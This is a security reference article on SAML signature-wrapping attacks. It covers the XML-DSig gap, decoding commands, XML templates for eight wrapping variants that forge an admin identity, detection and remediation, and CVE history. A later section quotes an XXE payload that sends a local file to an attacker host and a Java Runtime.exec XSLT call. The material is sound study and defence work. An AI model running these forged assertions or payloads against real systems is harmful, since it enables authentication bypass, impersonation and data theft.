# SAML Signature Wrapping

XML Signature Wrapping (XSW) exploits the gap between the element a SAML service provider *cryptographically verifies* and the element its application code *actually reads*, letting a validly signed assertion vouch for identity data the identity provider never signed.

> [!warning] Authorized use only
> Signature wrapping against a live identity provider or service provider is an authentication-bypass attack. Test only against systems you are contracted to assess, and remember that the IdP is frequently a third party (Okta, Entra ID, Ping, ADFS) whose infrastructure is **not** in your scope even when the relying party is. Bulk XSW variant generation produces a burst of signature-validation failures that a mature SOC will see immediately — agree the noise budget before you start.

## Overview

A SAML 2.0 `<Response>` is a signed XML document, and the service provider (SP) trusts it because a `<ds:Signature>` proves the assertion came from the identity provider (IdP) unaltered. That trust rests on an assumption XML does not enforce: **that the element covered by the signature is the same element the application later reads the username out of.**

XSW breaks it. The attacker takes a genuine, validly signed response captured from their *own* legitimate login, **copies** the signed element somewhere the signature checker will still find it, and inserts an **unsigned, attacker-modified** copy where the application's XML lookup will find it *first*. Both are present. The signature validates perfectly — the signed bytes were never touched. The application reads the forged one and issues a session for whoever the attacker named.

Two things make SAML unusually exposed. **Verification and business logic are different code**: verification lives in an XML-DSig library walking a DOM, while identity extraction is often an XPath or `getElementsByTagName` call in application code, and neither knows what the other resolved. And **same-document references depend on `xs:ID` typing** — resolving `URI="#_asrt001"` correctly requires the parser to know which attribute is of type `ID`, which needs schema or DTD awareness that most SAML parsers deliberately disable (see [[SAML-Signature-Exclusion-and-Comment-Injection]] for why DTDs get switched off).

The technique was formalised in *On Breaking SAML: Be Whoever You Want to Be* (Somorovsky, Mayer, Schwenk, Kampmann, Jensen — USENIX Security 2012), which found signature-wrapping bypasses in 11 of 14 tested SAML frameworks. Fourteen years later it is still producing critical CVEs: **CVE-2022-41912** (crewjam/saml Go library before 0.4.9, "vulnerable to an authentication bypass when processing SAML responses containing multiple Assertion elements", CVSS 3.1 base 9.8) and **CVE-2025-25291** (ruby-saml before 1.12.4 / 1.18.0, "due to a parser differential… That allows an attacker to be able to execute a Signature Wrapping attack", CVSS 3.1 base 9.8).

---

## How It Works

### The XML Signature reference model

*XML Signature Syntax and Processing Version 1.1* (W3C Recommendation, 11 April 2013) splits verification into two independent steps, defined in §3.2 *Core Validation*:

1. **Reference validation** (§3.2.1) — for every `<ds:Reference>` in `<ds:SignedInfo>`, dereference its `URI`, apply the listed transforms, digest the result, and compare against `<ds:DigestValue>`.
2. **Signature validation** (§3.2.2) — canonicalise `<ds:SignedInfo>` and verify `<ds:SignatureValue>` over it with the signer's key.

Step 2 proves *the list of references and digests* was not tampered with. Step 1 proves *the referenced content* matches its digest. Neither step says anything about which element the consuming application will later treat as authoritative. That is the entire vulnerability class.

The `URI` attribute and its dereferencing rules live in §4.4.3.1, the processing model in §4.4.3.2, and same-document references — the `#id` form SAML uses — in §4.4.3.3.

### What SAML constrains, and what it leaves open

*Assertions and Protocols for the OASIS Security Assertion Markup Language (SAML) V2.0* (OASIS Standard, 15 March 2005 — `saml-core-2.0-os`) narrows XML Signature considerably in §5.4 *XML Signature Profile*:

- §5.4.1 — "SAML assertions and protocols MUST use enveloped signatures when signing assertions and protocol messages."
- §5.4.2 — "Signatures MUST contain a single `<ds:Reference>` containing a same-document reference to the ID attribute value of the root element of the assertion or protocol message being signed. For example, if the ID attribute value is `"foo"`, then the URI attribute in the `<ds:Reference>` element MUST be `"#foo"`."
- §5.4.3 — "SAML implementations SHOULD use Exclusive Canonicalization [Excl-C14N], with or without comments".
- §5.4.4 — signatures "SHOULD NOT contain transforms other than the enveloped signature transform … or the exclusive canonicalization transforms", and crucially: "If they do not, verifiers MUST ensure that no content of the SAML message is excluded from the signature."

That last clause is the specification telling implementers, in 2005, exactly what XSW would later exploit — and it is routinely ignored.

Here is a well-formed, single-assertion response with an assertion-level signature. Every XSW variant below is a rearrangement of this document:

```xml
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
                ID="_resp001" InResponseTo="_req001" Version="2.0"
                Destination="https://sp.corp.example/acs"
                IssueInstant="2026-08-20T09:14:02Z">
  <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
  <samlp:Status>
    <samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
  </samlp:Status>
  <saml:Assertion ID="_asrt001" Version="2.0" IssueInstant="2026-08-20T09:14:02Z">
    <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
      <ds:SignedInfo>
        <ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>
        <ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>
        <ds:Reference URI="#_asrt001">
          <ds:Transforms>
            <ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/>
            <ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>
          </ds:Transforms>
          <ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>
          <ds:DigestValue>Kx9xF0m2rQ3l5vJ8pV1sN4tY7uZ0aB2cD4eF6gH8iJk=</ds:DigestValue>
        </ds:Reference>
      </ds:SignedInfo>
      <ds:SignatureValue>QmFzZTY0U2lnbmF0dXJlQnl0ZXNIZXJl...</ds:SignatureValue>
      <ds:KeyInfo>
        <ds:X509Data><ds:X509Certificate>MIIDdzCCAl+gAwIBAgIE...</ds:X509Certificate></ds:X509Data>
      </ds:KeyInfo>
    </ds:Signature>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">alice@corp.example</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData InResponseTo="_req001"
                                      Recipient="https://sp.corp.example/acs"
                                      NotOnOrAfter="2026-08-20T09:19:02Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore="2026-08-20T09:13:32Z" NotOnOrAfter="2026-08-20T09:19:02Z">
      <saml:AudienceRestriction>
        <saml:Audience>https://sp.corp.example/metadata</saml:Audience>
      </saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AuthnStatement AuthnInstant="2026-08-20T09:14:00Z" SessionIndex="_sess001">
      <saml:AuthnContext>
        <saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef>
      </saml:AuthnContext>
    </saml:AuthnStatement>
  </saml:Assertion>
</samlp:Response>
```

The `<ds:Signature>` sits inside the assertion, immediately after `<saml:Issuer>`, and its single `<ds:Reference URI="#_asrt001">` points back at the assertion that contains it — the enveloped arrangement §5.4.1 requires. Every variant below leaves those bytes untouched and only changes *where in the tree they sit*.

### The gap: two different node resolutions

```text
  Same document, two independent lookups
  ──────────────────────────────────────────────────────────────
  XML-DSig library                     Application code
  ────────────────                     ────────────────
  read SignedInfo/Reference/@URI       xpath("//saml:Assertion[1]")
        │  "#_asrt001"                       │   or
        ▼                                    ▼
  getElementById("_asrt001")           doc.getElementsByTagName("Assertion").item(0)
        │                                    │
        ▼                                    ▼
  ┌───────────────────┐               ┌───────────────────┐
  │ ORIGINAL assertion│               │ EVIL assertion    │
  │ NameID=alice      │               │ NameID=admin      │
  │ digest MATCHES ✔  │               │ unsigned          │
  └───────────────────┘               └───────────────────┘
        │                                    │
        ▼                                    ▼
   "signature valid"                   session as admin
  ──────────────────────────────────────────────────────────────
```

### Why the ID does not save you

`getElementById` only works if the parser knows `ID` is of type `xs:ID`. It learns that from a DTD or an XML Schema. SAML parsers disable DTD loading to prevent XXE, and full schema validation is expensive, so many implementations fall back to:

- an XPath expression matching `@ID` textually, which happily returns **multiple** nodes when IDs are duplicated;
- `getElementsByTagNameNS("*", "Assertion").item(0)` — position, not identity;
- a *different* parser for verification than for extraction.

That last case is **CVE-2025-25291**: "ReXML and Nokogiri parse XML differently; the parsers can generate entirely different document structures from the same XML input." No wrapping of the classic kind is even required — the two libraries simply disagree about what the document *is*.

### The attacker's raw material

XSW does not forge a signature. It **reuses** one. The attacker therefore needs a legitimately signed assertion, which they get for free by logging in with their own low-privilege account at the same IdP. Everything after that is DOM surgery on a message they are entitled to hold.

---

## Finding It

**1 — Capture and decode the response.** The HTTP-POST binding (`saml-bindings-2.0-os` §3.5.4) is plain Base64; the HTTP-Redirect binding (§3.4.4.1) applies raw DEFLATE per RFC 1951 *before* Base64, with no zlib or gzip header:

```bash
# HTTP-POST binding — Base64 only
echo "$SAMLRESPONSE" | base64 -d | xmllint --format -

# HTTP-Redirect binding — raw DEFLATE (window -15) then Base64
echo "$SAMLRESPONSE_REDIRECT" | base64 -d \
  | python3 -c "import sys,zlib; sys.stdout.buffer.write(zlib.decompressobj(-15).decompress(sys.stdin.buffer.read()))" \
  | xmllint --format -
```

**2 — Map what is actually signed.** This is the single most important step; every later result is meaningless without it.

```bash
# Where do Signature elements live, and what do their References point at?
xmlstarlet sel -t \
  -m "//*[local-name()='Signature']" \
    -v "concat('signature parent: ', local-name(..), '  ref: ')" \
    -v ".//*[local-name()='Reference']/@URI" -n \
  response.xml

# How many assertions, and what IDs do they carry?
xmlstarlet sel -t -v "count(//*[local-name()='Assertion'])" -n response.xml
xmlstarlet sel -t -m "//*[local-name()='Assertion']" -v "@ID" -n response.xml
```

Record which of the three layouts you are facing, because it decides which variants can work:

| Layout | `<ds:Signature>` sits in | Applicable variants |
| --- | --- | --- |
| Response-signed | `<samlp:Response>` | XSW1, XSW2 |
| Assertion-signed | `<saml:Assertion>` | XSW3–XSW8 |
| Both signed | Response *and* Assertion | Try both sets; strip one signature at a time |

**3 — Establish a round-trip baseline.** Decode, re-encode **without any modification**, and replay. If the unmodified message is rejected, you have an encoding problem — URL-decoding of the form field, added whitespace, wrong DEFLATE window — and every subsequent "failed attack" tells you nothing.

**4 — Identify the consumed identity field.** Log in as two different accounts and diff the assertions. Whatever differs and shows up in the SP session is what you must forge — usually `<saml:NameID>`, sometimes an `<saml:Attribute>` such as `groups`, `role` or `uid`. Wrapping a `NameID` on an SP that keys sessions off an attribute achieves nothing.

**5 — Positive-control checks.** Before concluding "not vulnerable", confirm the SP rejects (a) an assertion with one byte of the `NameID` changed and no other edit, and (b) an assertion with the `<ds:Signature>` removed entirely. If (a) is accepted, the signature is not being checked at all and you do not need XSW — see [[SAML-Signature-Exclusion-and-Comment-Injection]].

---

## Exploitation

The eight canonical positions are those implemented by **SAML Raider**, whose source states they are "the 8 common XML Signature Wrapping attacks implemented, which were found in a paper called *On Breaking SAML: Be Whoever You Want to Be*". In every case the tool clones the signed element, strips the clone's `<ds:Signature>`, substitutes attacker values into whichever copy the application is expected to read, and re-IDs one of them so the `Reference` still resolves to untouched bytes.

### XSW1 and XSW2 — Response-level signature

Both start by cloning `<samlp:Response>`, stripping the clone's signature, mutating the in-place original into the evil message, and re-labelling it `ID="_evil_response_ID"`. The retained `<ds:Signature>` still carries `URI="#_resp001"`, which now resolves to the nested clone. They differ only in **where the clone is parked**.

**XSW1** — clone appended *inside* the `<ds:Signature>` element (an enveloping placement that is schema-invalid, and therefore only survives a parser that does not schema-validate):

```xml
<samlp:Response ID="_evil_response_ID">
  <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
  <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
    <ds:SignedInfo>
      <ds:Reference URI="#_resp001">                    <!-- resolves to the clone below -->
        <ds:DigestValue>Kx9xF0m2rQ3l5vJ8pV1sN4tY7uZ0aB2cD4eF6gH8iJk=</ds:DigestValue>
      </ds:Reference>
    </ds:SignedInfo>
    <ds:SignatureValue>QmFzZTY0U2lnbmF0dXJlQnl0ZXNIZXJl...</ds:SignatureValue>
    <ds:KeyInfo>...</ds:KeyInfo>

    <samlp:Response ID="_resp001">                      <!-- pristine clone, own Signature removed -->
      <saml:Assertion ID="_asrt001">
        <saml:Subject><saml:NameID>alice@corp.example</saml:NameID></saml:Subject>
      </saml:Assertion>
    </samlp:Response>
  </ds:Signature>

  <samlp:Status>
    <samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
  </samlp:Status>
  <saml:Assertion ID="_asrt001">                        <!-- what the SP reads -->
    <saml:Subject><saml:NameID>admin@corp.example</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

**XSW2** — identical, except the clone is inserted as a **sibling immediately before** the `<ds:Signature>` rather than inside it (a detached placement):

```xml
<samlp:Response ID="_evil_response_ID">
  <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
  <samlp:Response ID="_resp001">                        <!-- pristine clone, Signature removed -->
    <saml:Assertion ID="_asrt001">
      <saml:Subject><saml:NameID>alice@corp.example</saml:NameID></saml:Subject>
    </saml:Assertion>
  </samlp:Response>
  <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
    <ds:SignedInfo><ds:Reference URI="#_resp001">...</ds:Reference></ds:SignedInfo>
    <ds:SignatureValue>...</ds:SignatureValue>
  </ds:Signature>
  <saml:Assertion ID="_asrt001">
    <saml:Subject><saml:NameID>admin@corp.example</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

The pair exists because libraries route enveloping and detached signature layouts through different code paths; one is frequently hardened while the other is not.

### XSW3 and XSW4 — sibling and parent placement of the evil assertion

**XSW3** clones the assertion, mutates the clone, strips its signature, re-IDs it `_evil_assertion_ID`, and inserts it as a **preceding sibling** of the untouched original. This is the classic "two assertions, application takes the first" case — precisely the bug in **CVE-2022-41912**:

```xml
<samlp:Response ID="_resp001">
  <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
  <samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>

  <saml:Assertion ID="_evil_assertion_ID">              <!-- first in document order, unsigned -->
    <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
    <saml:Subject>
      <saml:NameID>admin@corp.example</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData InResponseTo="_req001"
                                      Recipient="https://sp.corp.example/acs"
                                      NotOnOrAfter="2026-08-20T09:19:02Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <!-- Conditions and AuthnStatement cloned verbatim from the original;
         leave them intact or the SP may reject on validity grounds -->
  </saml:Assertion>

  <saml:Assertion ID="_asrt001">                         <!-- untouched, signature still valid -->
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
      <ds:SignedInfo><ds:Reference URI="#_asrt001">...</ds:Reference></ds:SignedInfo>
      <ds:SignatureValue>QmFzZTY0U2lnbmF0dXJlQnl0ZXNIZXJl...</ds:SignatureValue>
    </ds:Signature>
    <saml:Subject><saml:NameID>alice@corp.example</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

**XSW4** places the evil assertion as the **last child of the Response** and moves the original signed assertion **inside** it, so the signed node becomes a descendant of the forged one. This defeats logic that reads "the last assertion" or "the assertion nearest the document root".

```xml
<samlp:Response ID="_resp001">
  <saml:Issuer>...</saml:Issuer>
  <samlp:Status>...</samlp:Status>
  <saml:Assertion ID="_evil_assertion_ID">              <!-- unsigned wrapper -->
    <saml:Subject><saml:NameID>admin@corp.example</saml:NameID></saml:Subject>
    <saml:Assertion ID="_asrt001">                       <!-- signed original nested inside -->
      <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
        <ds:SignedInfo><ds:Reference URI="#_asrt001">...</ds:Reference></ds:SignedInfo>
      </ds:Signature>
      <saml:Subject><saml:NameID>alice@corp.example</saml:NameID></saml:Subject>
    </saml:Assertion>
  </saml:Assertion>
</samlp:Response>
```

### XSW5, XSW6 and XSW8 — the evil assertion keeps the signature

These three invert the arrangement: the **in-place** assertion is mutated into the evil one *and keeps the original `<ds:Signature>` child*, while a pristine, signature-stripped copy is parked where the `Reference` will find it. To the reader the malicious assertion looks signed; the digest is actually satisfied by the copy.

- **XSW5** — pristine copy appended as the last child of `<samlp:Response>`.
- **XSW6** — pristine copy appended *inside* the evil assertion's own `<ds:Signature>` element.
- **XSW8** — pristine copy wrapped in a newly created `<Object>` element appended to that `<ds:Signature>`. `<ds:Object>` is a legitimate XMLDSig container, which makes XSW8 the most schema-plausible of the set and the one most likely to slip past a partially hardened parser.

```xml
<!-- XSW8 -->
<samlp:Response ID="_resp001">
  <saml:Assertion ID="_evil_assertion_ID">              <!-- application reads this -->
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
      <ds:SignedInfo><ds:Reference URI="#_asrt001">...</ds:Reference></ds:SignedInfo>
      <ds:SignatureValue>QmFzZTY0U2lnbmF0dXJlQnl0ZXNIZXJl...</ds:SignatureValue>
      <Object>
        <saml:Assertion ID="_asrt001">                   <!-- digest checker reads this -->
          <saml:Subject><saml:NameID>alice@corp.example</saml:NameID></saml:Subject>
        </saml:Assertion>
      </Object>
    </ds:Signature>
    <saml:Subject><saml:NameID>admin@corp.example</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### XSW7 — hiding the evil assertion in an extension element

XSW7 creates an `<Extensions>` element, inserts it before the assertion, and puts the signature-stripped evil clone inside it. The original signed assertion is left completely untouched — nothing about it changes, which makes XSW7 the least invasive variant and the one most likely to survive strict signature checking. It targets implementations that search the *whole document* for an assertion (`//Assertion`, `getElementsByTagName("Assertion")`) rather than only the direct children of `<samlp:Response>`.

```xml
<samlp:Response ID="_resp001">
  <saml:Issuer>...</saml:Issuer>
  <Extensions>                                           <!-- created without a namespace -->
    <saml:Assertion ID="_asrt001">
      <saml:Subject><saml:NameID>admin@corp.example</saml:NameID></saml:Subject>
    </saml:Assertion>
  </Extensions>
  <saml:Assertion ID="_asrt001">                         <!-- pristine and validly signed -->
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">...</ds:Signature>
    <saml:Subject><saml:NameID>alice@corp.example</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

> [!note] XSW9 is not in the shipped set
> SAML Raider's source carries an `applyXSW9` targeting **CVE-2019-3465** (XmlSecLibs before 3.0.3 as used by SimpleSAMLphp up to 1.17.6, CVSS 3.1 base 8.8) but comments it out of the menu: *"XSW9 was removed b/c it does not work."* Do not report it as an available variant.

### Working the variants by hand

```bash
# Decode, edit, re-encode for the HTTP-POST binding
echo "$SAMLRESPONSE" | base64 -d | xmllint --format - > original.xml
cp original.xml xsw3.xml && "$EDITOR" xsw3.xml
base64 -w0 xsw3.xml            # paste back into the SAMLResponse form field

# Re-encode for the HTTP-Redirect binding
python3 -c "import zlib,base64; d=open('xsw3.xml','rb').read(); \
c=zlib.compressobj(9,zlib.DEFLATED,-15); print(base64.b64encode(c.compress(d)+c.flush()).decode())"
```

Fire the variants one at a time and record the SP's response for each. Three outcomes matter, and they are easy to confuse:

| SP response | Meaning |
| --- | --- |
| Signature-validation error | The verifier resolved your forged node — wrapping failed at step 1. Move the clone. |
| Login succeeds as the *original* user | Signature validated against the clone, but the app also read the clone. Move the **evil** node instead. |
| Login succeeds as the *forged* user | Confirmed authentication bypass. Stop and capture evidence. |

Automation, tooling setup and re-signing workflow are covered in [[SSO-Testing-Tooling]].

---

## Impact

| Dimension | Effect |
| --- | --- |
| Authentication | Complete bypass — log in as any user the IdP could name, with no credential and no MFA prompt at the SP |
| Authorization | Privilege escalation where the SP maps a signed `role`/`groups` attribute; wrap the attribute instead of the `NameID` |
| Confidentiality | Full read access to whatever the impersonated principal can reach |
| Integrity | Full write access as that principal; actions attribute to the victim in application audit logs |
| Detectability | Low at the application layer — sessions look like ordinary successful SSO logins |
| Blast radius | Every SP federated to the same IdP that shares the flawed library; a single vulnerable dependency version can cover an entire estate |
| Prerequisites | One valid low-privilege account at the IdP, plus the ability to intercept and modify the browser's POST to the ACS endpoint |
| Typical severity | Critical — the three reference CVEs score CVSS 3.1 base 9.8 (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |

---

## Detection

- **Alert on any `<samlp:Response>` containing more than one `<saml:Assertion>`.** Almost no production IdP emits multiple assertions; treat it as an attack until proven otherwise. This one rule catches XSW3–XSW8 outright.
- **Alert on nested `<samlp:Response>` or `<saml:Assertion>` elements** — a Response inside a `<ds:Signature>`, or an Assertion inside an Assertion, has no legitimate meaning in the Web Browser SSO profile.
- **Alert on `<ds:Signature>` elements containing anything other than `SignedInfo`, `SignatureValue`, `KeyInfo` and a schema-conformant `Object`.** XSW1, XSW6 and XSW8 all park content there.
- **Alert on duplicate or reused assertion `ID` values.** SPs that implement the one-time-use cache mandated by `saml-profiles-2.0-os` §4.1.4.5 already have this data; wire it to alerting rather than silent rejection.
- **Alert on `<Extensions>` elements at Response level**, especially namespace-less ones, which is the XSW7 signature.
- **Log every signature-validation failure with the full raw message.** A cluster of failures from one source address inside a few minutes is XSW variant sweeping, not a clock-skew problem.
- **Correlate assertion `ID` against your issued `AuthnRequest` IDs.** A successful ACS POST whose `InResponseTo` matches no request you issued is either an unsolicited IdP-initiated response (see [[SAML-Replay-and-RelayState-Abuse]]) or a replayed captured message.
- **Watch dependency versions as a detection surface.** Inventory `ruby-saml`, `omniauth-saml`, `crewjam/saml`, `python3-saml`, `xmlseclibs` and `OneLogin`-derived forks; a version below the fixed release *is* the finding.

---

## Remediation

- **Resolve the assertion by its signed `ID`, never by position.** After verification, extract the exact node the `<ds:Reference>` URI dereferenced to, and pass *that node object* to the identity-extraction code. Do not re-query the document.
- **Reject any response containing more than one assertion**, unless a documented business requirement demands otherwise. This is the single highest-value change available.
- **Use one parser for the whole message.** CVE-2025-25291 exists purely because verification and extraction used different XML libraries. Verify and read with the same DOM instance.
- **Enforce the SAML XML Signature profile** from `saml-core-2.0-os` §5.4: exactly one `<ds:Reference>`, a same-document `#ID` reference to the root element being signed, enveloped signature only, and only the enveloped-signature and exclusive-c14n transforms. Reject anything else rather than attempting to process it — §5.4.4 permits verifiers to "reject signatures that contain other transform algorithms as invalid".
- **Require the assertion itself to be signed** when the HTTP-POST binding is used — `saml-profiles-2.0-os` §4.1.4.5: "If the HTTP POST binding is used to deliver the `<Response>`, the enclosed assertion(s) MUST be signed." A Response-only signature leaves XSW1/XSW2 open.
- **Schema-validate against the SAML 2.0 XSDs** before processing. Every variant above except XSW3 and XSW7 produces schema-invalid XML, and XSW7's namespace-less `<Extensions>` fails too.
- **Encrypt assertions** (`<saml:EncryptedAssertion>`) where the deployment allows it. An attacker who cannot read or reconstruct the plaintext cannot rearrange it.
- **Patch and pin the library.** Fixed versions for the CVEs cited here: ruby-saml 1.12.4 / 1.18.0, omniauth_saml 1.10.6 / 2.1.3 / 2.2.3 (CVE-2025-25291); crewjam/saml 0.4.9 (CVE-2022-41912); XmlSecLibs 3.0.3 and SimpleSAMLphp above 1.17.6 (CVE-2019-3465).
- **Never hand-roll XML-DSig validation.** The failure modes above are subtle enough that four separate widely-audited libraries shipped them; a bespoke implementation will not do better.
- **Add a regression test that replays a wrapped assertion.** Keep one XSW3 and one XSW8 sample in the test suite so a future refactor cannot silently reintroduce positional lookup.

---

## A distinct bug class in the same pipeline: RCE via the Transform chain (Felix Wilhelm, 2022)

> [!note] This is not signature wrapping
> Felix Wilhelm's *Hacking the Cloud With SAML* (Hexacon 2022) opens by explicitly ruling XSW
> out of scope: "Not a talk about authentication bypasses (e.g. signature wrapping) — we are
> looking for implementation flaws that lead to OS-level access." It belongs here because it
> targets the same `<ds:Reference>`/`<ds:Transform>` processing that XSW abuses, and a tester
> auditing one should know about the other, not because it is a wrapping variant.

XSW exploits *which node* gets read after the signature is checked. Wilhelm's talk exploits
*what runs* while the signature is being checked — because §3.2.1 of XML-DSig Core Validation
(see [How It Works](#the-xml-signature-reference-model) above) requires the verifier to
dereference every `<ds:Reference>` `URI` and apply its listed `<ds:Transform>` chain **before**
comparing the digest, an XML Signature can specify a Transform whose algorithm is a full
programming language: XSLT. Whether the signature ultimately validates is irrelevant — the
Transform has already run by then. Wilhelm frames the implementation-order hazard directly:
when a verifier checks "(B) is the referenced data valid" before, or interleaved with, "(A.1)
is `SignedInfo` correctly signed / (A.2) by a trusted key", an **unauthenticated** attacker gets
to choose their own Transform chain, because nothing has confirmed the message is genuine yet.
Multi-tenant SaaS SPs are named as the sharpest case, and the attack direction reverses too — an
SP that validates signatures from IdPs it federates with can be attacked *by* a malicious IdP.

Three CVEs from the talk, each a different Transform-processing library:

- **CVE-2022-34716 — XXE during signature re-verification (.NET, `System.Security.Cryptography.Xml`).**
  Each Transform's output has to be reparsed as XML to feed the next step, and the internal
  reader is configured with `DtdProcessing.Parse` behind a resolver named `XmlSecureResolver`
  that — despite the name — still resolves external entities. A `<Response>` whose signed
  content decodes to `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker/test.dtd">%xxe;]>`
  pulls a second, attacker-hosted DTD that chains a parameter-entity read-and-exfiltrate
  (`<!ENTITY % file SYSTEM "file:///tmp/secret">` → `<!ENTITY % eval "<!ENTITY &#x25; exfiltrate
  SYSTEM 'http://attacker/test?x=%file;'>">%eval;%exfiltrate;`) — the classic out-of-band XXE
  primitive from [[XML-eXternal-entity(XXE)-Injection]], reached through signature verification
  rather than through document upload.
- **CVE-2022-29824 — heap-buffer-overflow in libxml2's `xmlBufAdd`.** An integer overflow when a
  buffer's `use + len + 2` calculation approaches 2^32 normally needs enormous input to reach,
  but an XSLT Transform's own string-building primitives (`concat`, repetition) generate that
  volume server-side from a small request — libxml2/libxslt back `xmlsec`, the C implementation
  underneath `python3-saml` and several other bindings, so this is remotely triggerable from a
  small SAML message.
- **CVE-2022-34169 — integer truncation in XSLTC, arbitrary JVM bytecode execution.** XSLTC (the
  Xalan-derived XSLT-to-JVM-bytecode JIT compiler bundled in OpenJDK and reachable through
  `javax.xml.crypto` XML-DSig by default up to JDK 17) adds every stylesheet constant — strings,
  numbers, floats — to a class file's constant pool without enforcing the JVM class format's
  hard limit of 65,535 entries (`u2 constant_pool_count`, per the JVM spec §4). A stylesheet
  with more constants than that truncates `constant_pool_count` on serialization, so everything
  written *after* the intended pool boundary — `access_flags`, `this_class`, `methods_count`,
  method bodies — gets reinterpreted as attacker-controlled constant-pool entries instead.
  Wilhelm's slides walk the resulting primitive step by step: `CONSTANT_Double_info` entries
  (tag `0x06` + 8 controlled bytes) are used as an 8-byte-write gadget to forge a class header,
  method table, and a `Code` attribute holding arbitrary bytecode, with a dynamically-sized
  attribute entry used to skip past whatever legitimate output XSLTC still appended afterward.
  Xalan's Java extension-function feature — nominally disabled but still compiled in — supplies
  the last step, resolving arbitrary classes/methods (`xmlns:rt="java.lang.Runtime"`,
  `rt:exec(rt:getRuntime(),'...')`) for a working `<xsl:value-of>` RCE primitive. The published
  exploit is on Project Zero's issue tracker (linked below); the write-up is *Gregor Samsa:
  Exploiting Java's XML Signature Verification*.

None of these three require breaking a signature at all — the payload runs during verification
regardless of the outcome, which is why Wilhelm's own framing ("implementation flaws that lead
to OS-level access", not "authentication bypasses") is the accurate one to carry into a test
plan: audit the Transform chain and the parser configuration behind it as pre-auth attack
surface, separately from — and in addition to — the node-resolution gap XSW exploits.

---

## References

- OASIS, *Assertions and Protocols for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-core-2.0-os`, §5.4 XML Signature Profile (§5.4.1 signing formats, §5.4.2 references, §5.4.3 canonicalization method, §5.4.4 transforms). <http://docs.oasis-open.org/security/saml/v2.0/saml-core-2.0-os.pdf>
- OASIS, *Profiles for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-profiles-2.0-os`, §4.1.4.3 Response message processing rules, §4.1.4.5 POST-specific processing rules. <http://docs.oasis-open.org/security/saml/v2.0/saml-profiles-2.0-os.pdf>
- OASIS, *Bindings for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-bindings-2.0-os`, §3.4.4.1 DEFLATE encoding, §3.5.4 HTTP-POST message encoding. <http://docs.oasis-open.org/security/saml/v2.0/saml-bindings-2.0-os.pdf>
- W3C, *XML Signature Syntax and Processing Version 1.1*, W3C Recommendation, 11 April 2013 — §3.2 Core Validation, §4.4.3 The Reference Element. <https://www.w3.org/TR/xmldsig-core1/>
- W3C, *Exclusive XML Canonicalization Version 1.0*, W3C Recommendation, 18 July 2002. <https://www.w3.org/TR/xml-exc-c14n/>
- Somorovsky, Mayer, Schwenk, Kampmann, Jensen, *On Breaking SAML: Be Whoever You Want to Be*, USENIX Security Symposium, 2012.
- NVD — CVE-2025-25291 (ruby-saml parser differential, CVSS 3.1 base 9.8, published 12 March 2025); CVE-2022-41912 (crewjam/saml multiple-assertion bypass, 9.8, 28 November 2022); CVE-2019-3465 (XmlSecLibs / SimpleSAMLphp, 8.8, 7 November 2019). <https://nvd.nist.gov/>
- Compass Security, *SAML Raider* — `XSWHelpers.java`, the reference implementation of XSW1–XSW8. <https://github.com/CompassSecurity/SAMLRaider>
- Felix Wilhelm, *Hacking the Cloud With SAML*, Hexacon, 2022 (Google Project Zero). <https://www.youtube.com/watch?v=WHn-6xHL7mI>
- Felix Wilhelm, *Gregor Samsa: Exploiting Java's XML Signature Verification*, Project Zero, 2 November 2022 — CVE-2022-34169 (XSLTC constant-pool truncation, RCE). <https://projectzero.google/2022/11/gregor-samsa-exploiting-java-xml.html>
- Project Zero issue tracker, bug 2290 — the published XSLTC exploit chain. <https://bugs.chromium.org/p/project-zero/issues/detail?id=2290>
